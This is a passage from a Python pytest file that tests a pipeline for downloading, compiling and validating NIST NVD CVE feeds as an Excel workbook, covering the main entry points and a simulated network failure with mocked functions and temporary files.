    monkeypatch.setattr(validate_xlsx, "DATA_DIR", data_dir)
    monkeypatch.setattr(validate_xlsx, "XLSX_PATH", out)

    assert validate_xlsx.main() == 0


def test_validate_xlsx_main_block_no_feeds(tmp_path):
    """Test validate_xlsx __main__ exits with main()'s code (lines 182-185)."""
    import runpy

    script_copy = tmp_path / "validate_xlsx.py"
    script_copy.write_text(
        (ROOT / "validate_xlsx.py").read_text(encoding="utf-8"), encoding="utf-8"
    )

    # Empty data dir -> main() returns 1 -> sys.exit(1).
    (tmp_path / "output").mkdir()
    (tmp_path / "output" / "NIST_CVE_Compiled.xlsx").write_bytes(b"stub")

    with pytest.raises(SystemExit) as excinfo:
        runpy.run_path(str(script_copy), run_name="__main__")
    assert excinfo.value.code == 1


def test_run_pipeline_main_block_success(tmp_path, monkeypatch):
    """Test run_pipeline __main__ exits with main()'s code (lines 81-82)."""
    import run_pipeline

    project_root = tmp_path / "project"
    project_root.mkdir()

    # Create valid output structure for each stage
    (project_root / "nvd_data").mkdir()
    (project_root / "output").mkdir()

    # Create valid feed file for json_to_xlsx to process
    (project_root / "nvd_data" / "nvdcve-2.0-2024.json").write_text(
        json.dumps({"vulnerabilities": []}), encoding="utf-8"
    )

    # Create a minimal workbook for validate_xlsx
    from openpyxl import Workbook

    wb = Workbook()
    ws = wb.active
    ws.title = "INDEX"
    ws.append(["CVE ID", "Year/Sheet", "Severity", "Base Score", "Summary (Short Description)"])
    wb.save(project_root / "output" / "NIST_CVE_Compiled.xlsx")
    wb.close()

    # Mock run_command to simulate all stages succeeding
    monkeypatch.setattr(run_pipeline, "run_command", lambda script, desc: True)

    result = run_pipeline.main()
    assert result == 0


def test_download_nvd_main_block_network_failure(tmp_path, monkeypatch):
    """Test download_nvd __main__ exits 1 when feed fetch fails (lines 250-253)."""
    import download_nvd

    # Create a mock requests module with RequestException
    mock_requests = type("obj", (object,), {})()
    mock_requests.RequestException = requests.RequestException

    def fake_get(*args, **kwargs):
        raise requests.RequestException("no network in tests")

    mock_requests.get = fake_get

    # Patch requests on the download_nvd module
    monkeypatch.setattr(download_nvd, "requests", mock_requests)

    result = download_nvd.download_and_extract_feeds()
    assert result is False  # Will exit with code 1
